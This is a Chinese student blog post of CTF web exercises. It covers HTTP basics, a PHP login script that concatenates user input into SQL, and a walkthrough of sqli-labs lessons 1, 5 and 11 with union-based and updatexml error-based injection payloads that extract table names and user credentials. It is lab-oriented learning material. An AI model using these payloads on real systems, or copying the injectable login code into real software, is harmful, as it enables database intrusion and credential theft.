---
title: "web方向任务"
date: 2025-10-27 20:00:00
categories:
  - CTF
tags:
  - CTF
  - Web
---
目录索引：

<!-- more -->

# 任务一

## ·HTTP的请求方式

| 方法 | 描述 |
|---|---|
| GET | 从服务器**获取**资源。 |
| POST | 向服务器发送数据以**创建**新资源。发送的数据包含在请求体中。 |
| PUT | 向服务器发送数据以**更新**现有资源。 |
| DELETE | 从服务器**删除**指定的资源。 |
| PATCH | 对资源进行部分**修改**。 （只更改部分数据） |
| HEAD | 类似于 GET，但服务器只返回响应的头部，不返回实际数据。 |

## ·响应码

**200（ok）**<br>请求成功。一般用于get和post请求
**301（moved permanently）**<br>永久移动。资源移动到了新的URI，返回信息会包含新的URI，浏览器会自动定向新的。日后请求由新的代替
**302（Found）**<br>临时移动资源被临时移动，客户端使用原有的URI
**404（Not Found）**<br>服务器无法根据客户端请求响应界面
**500**<br>服务器内部错误

1xx：（信息）收到了
    
    
        2xx：（成功）接收并处理中
    
    
        3xx：（重定向）需进一步操作
    
    
        4xx:（客户端错误）请求有语法错误或无法完成请求
    
    
        5xx：（服务器错误）服务器在处理过程中有误

这里正确关闭了第一个批注布局

## ·HTTP 请求示例

POST /api/graphs/fulltext-search?haha=123 HTTP/1.1<br>Host: localhost<br>Cookie: xxx=xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx<br>User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML,like Gecko) Chrome/140.0.0.0 Safari/537.36 Edg/140.0.0.0<br>Sec-Ch-Ua: “Chromium”;v=”140”, “Not=A?Brand”;v=”24”, “Microsoft Edge”;v=”140”Sec-Ch-Ua-Mobile: ?0<br>Accept: text/html<br>Referer: [https://osgraph.com/](https://osgraph.com/)<br>Accept-Encoding: gzip, deflate, br<br>Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6<br>Connection: close<br>Content-Type: application/x-www-form-urlencoded<br>Content-Length: 26<br>indexName=github&keyword=1

【解析】

提交给 /api/graphs/fulltext-search 参数是haha=123 用的HTTP/1.1协议（可能我学的还浅，觉得这里不应该有参数咳咳）

请求目标主机：localhost即服务器运行在自己主机上（所以这是自己搭建的靶机环境吗？）

会话令牌：xxx=xxxxxxxxxxxxxxxxxxxxxxxxxxx

客户端标识：mozilla/5.0兼容模式 用的Windows10 64位 edg浏览器

接收：客户端希望返回HTML文件

来源页面：https：//osgraph.com/

接受编码：gzip/deflate/br 压缩

接受语言：中文，英文，德语，美式英语

Tcp连接会在传输后关闭

内容类型：application/x-www-form-urlencoded

说明请求体数据经过url编码

内容长度：26字节

请求体：

索引名：GitHub 密码：1

---

# 任务二——语言基础

所有的学习资料来源于[菜鸟教程](https://www.runoob.com/)和ai<br>语言其实互通性还挺大的，感觉互相联想还是比较好理解的，但真正使用起来确实还是有点生疏和力不从心

## ·php

```bash
<?php
// login.php
// 纯 PHP 登录示例，使用单独文件的数据库连接
// 引入数据库连接
require 'db.php';
// 模拟接收表单数据（CLI 或 Web POST）
if (php_sapi_name() === 'cli') {
 echo "请输入用户名: ";
 $username = trim(fgets(STDIN));
web任务.md 2025-09-22
2 / 3
 echo "请输入密码: ";
 $password = trim(fgets(STDIN));
} else {
 $username = trim($_POST['username'] ?? '');
 $password = trim($_POST['password'] ?? '');
}
// 检查输入
if ($username === "" || $password === "") {
 echo "用户名和密码不能为空\n";
 exit;
}
// 查询数据库（明文密码示例）
$sql = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = $conn->query($sql);
if ($result && $result->num_rows > 0) {
 echo "登录成功！欢迎你，$username\n";
} else {
 echo "用户名或密码错误\n";
}
// 关闭数据库
$conn->close();
```

STCIN指键盘输入<br>fgets()：读取一行字<br>Trim：去\n，Tab，空格

$_POST：<br>用于接受表单内的数据<br>网页上让用户输入信息的区域<br>?? ’ ’：表示字段不存在

数据库连接对象$conn调用Query()方法，运行sql语句，然后将结果返给result变量

Num_rows查询语句返回的记录行数

## ·html

其实在对于博客的文章的渲染就用了html和css。天，觉得有的麻烦了，但视觉效果确实又会舒适很多，感觉在使用网页版荧光笔便利贴标签，但很明显其作用又不止如此。

```bash
<!-- login.html -->
<!doctype html>
web任务.md 2025-09-22
3 / 3
<html>
<head><meta charset="utf-8"><title>Login</title></head>
<body>
 <h3>登录</h3>
 <form action="/login.php" method="post">
 <label>用户名: <input type="text" name="username" /></label><br>
 <label>密码: <input type="password" name="password" /></label><br>
 <button type="submit">登录</button>
 </form>
</body>
</html>
<!-- upload.html -->
<!doctype html>
<html>
<body>
 <h3>上传文件</h3>
 <form action="/upload.php" method="post" enctype="multipart/form-data">
 <input type="file" name="file" />
 <button type="submit">上传</button>
 </form>
</body>
</html>
```

登录界面<br>有一个h3号标题 登录<br>两个输入框：<br>用户名/密码

用php后端实现的文件上传

---

# 任务三——sql注入

非常抱歉有那个懒病和拖延症，所以只完成最低要求的几个注入啦。（当然后续也许会继续“闯关”？

## less-1

```bash
?id=null' union select 1,2,3--+
?id=null' union select 1,2,,4--+
```

发现只有三栏<br>![less-1](https://sleepdayandnight.github.io/image/less-1-1.png)

获取所有数据库名<br>?id=null’ union select 1,database(),3–+<br>![less-1](https://sleepdayandnight.github.io/image/less-1-2.png)

获取所有表名

```bash
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
```

![less-1](https://sleepdayandnight.github.io/image/less-1-3.png)

获取所有栏名

```bash
?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_schema= 'security' and table_name='users'--+
```

![less-1](https://sleepdayandnight.github.io/image/less-1-4.png)

破解

```bash
?id=-1' union select 1,2,group_concat(id,username,password) from users--+
```

![less-1](https://sleepdayandnight.github.io/image/less-1-5.png)

## Less-5

由于无论输入何值，都没有正常的数据回显点，

“这个网站的程序，直接将我的用户输入（id参数），未经过任何有效的过滤或安全处理，就拼接到了SQL语句中执行了。”

数据库首先会执行我们嵌入在参数2中的子查询（如 (SELECT database())）。<br>拼接结果：将子查询的结果与参数2的其他部分拼接，形成一个完整的参数。<br>执行函数：数据库尝试执行该函数。<br>触发错误：由于拼接后的参数2是一个非法值，函数执行失败。<br>输出信息：在错误信息中，数据库会告诉我们“在处理 [拼接后的参数2] 时出错了”，从而泄露了数据。<br>XML是一种结构化的标记语言，用来存储和传输数据。

Updatexml<br>UPDATEXML(XML_document, XPath_string, new_value)<br>由于子查询只能返回单行单列，所以要多次查询

输入任意数值，都没有正常的数据回显点<br>当我们输入 ?id=1’

首先说明这是个字符型注入 （后续用id=1’–+可以确认）<br>说明这个网站的程序，直接将我的用户输入（id参数），未经过任何有效的过滤或安全处理，就拼接到了SQL语句中执行了。<br>于是考虑报错注入

于是考虑输入我们的payload<br>![less-5](https://sleepdayandnight.github.io/image/less-5-0.png)

Id=1’

对于漏洞注入的步骤<br>探测注入点<br>确认注入类型<br>直接payload攻击<br>数据库名

```bash
?id=1' and updatexml(1, concat('~', database(), '~'), 3)--+
```

```bash
?id=1' and updatexml(1, concat('~', (select table_name from information_schema.tables where table_schema='security' limit 0,1), '~'), 3)--+
```

![less-5](https://sleepdayandnight.github.io/image/less-5-1.png)<br>![less-5](https://sleepdayandnight.github.io/image/less-5-2.png)<br>![less-5](https://sleepdayandnight.github.io/image/less-5-3.png)<br>![less-5](https://sleepdayandnight.github.io/image/less-5-4.png)

依次返回emils referers uagents users<br>很明显我们需要的是users

```bash
?id=1' and updatexml(1, concat('~', (select column_name from information_schema.columns where table_name='users' limit 0,1), '~'), 3)--+
```

![less-5](https://sleepdayandnight.github.io/image/less-5-6.png)<br>![less-5](https://sleepdayandnight.github.io/image/less-5-7.png)<br>![less-5](https://sleepdayandnight.github.io/image/less-5-8.png)<br>USER,CURRENT_CONNECTIONS,TOTAL_CONNECTIONS,id,username,password

```bash
?id=1' and updatexml(1, concat('~', (select group_concat(id,username,password)from ‘users’), '~'), 3)--+
```

![less-5](https://sleepdayandnight.github.io/image/WPS%E5%9B%BE%E7%89%87(1).png)<br>后续同理 不赘述了

## less-11

输入1’<br>![less-11](https://sleepdayandnight.github.io/image/less-11-1.png)<br>说明存在sql注入 且为字符型<br>对url进行修改 无反应，说明参数是通过post传递，可以考虑用burpsuit，但有输入框，直接注入也可以<br>用1’ union select 1,2#试探了一下 有回显位置<br>![less-11](https://sleepdayandnight.github.io/image/less-11-2.png)<br>到1’ union select 1,2,3#<br>![less-11](https://sleepdayandnight.github.io/image/less11-3.png)<br>说明只有两列<br>后续和less-1一样<br>![less-11](https://sleepdayandnight.github.io/image/less-11-4.png)

.marginalia-layout {
    display: grid;
    grid-template-columns: 1fr 200px;
    gap: 40px;
    max-width: 1200px;
    margin: 20px auto;
}

.main-content-1, .main-article {
    position: relative;
}

.marginalia {
    position: sticky;
    top: 20px;
    border-left: 3px solid #e9ecef;
    padding-left: 20px;
    align-self: start;
    max-height: calc(100vh - 40px);
    overflow-y: auto;
}

.marginal-note {
    position: relative;
    margin-bottom: 15px;
    padding: 12px;
    background: #c2e0fd;
    border-radius: 6px;
    font-size: 0.9em;
    line-height: 1.4;
}

.note-marker {
    position: absolute;
    left: -22px;
    top: 50%;
    transform: translateY(-50%);
    width: 20px;
    height: 20px;
    background: #007cba;
    color: white;
    border-radius: 50%;
    display: flex;
    align-items: center;
    justify-content: center;
    font-size: 0.7em;
    font-weight: bold;
}

.note-content {
    color: #495057;
}

/* 确保普通内容不受影响 */
body > *:not(.marginalia-layout) {
    max-width: 800px;
    margin: 0 auto;
    display: block;
}

@media (max-width: 1024px) {
    .marginalia-layout {
        grid-template-columns: 1fr;
    }
    
    .marginalia {
        border-left: none;
        border-top: 3px solid #e9ecef;
        padding-left: 0;
        padding-top: 20px;
        max-height: none;
    }
    
    .note-marker {
        left: 12px;
        top: -8px;
    }
}
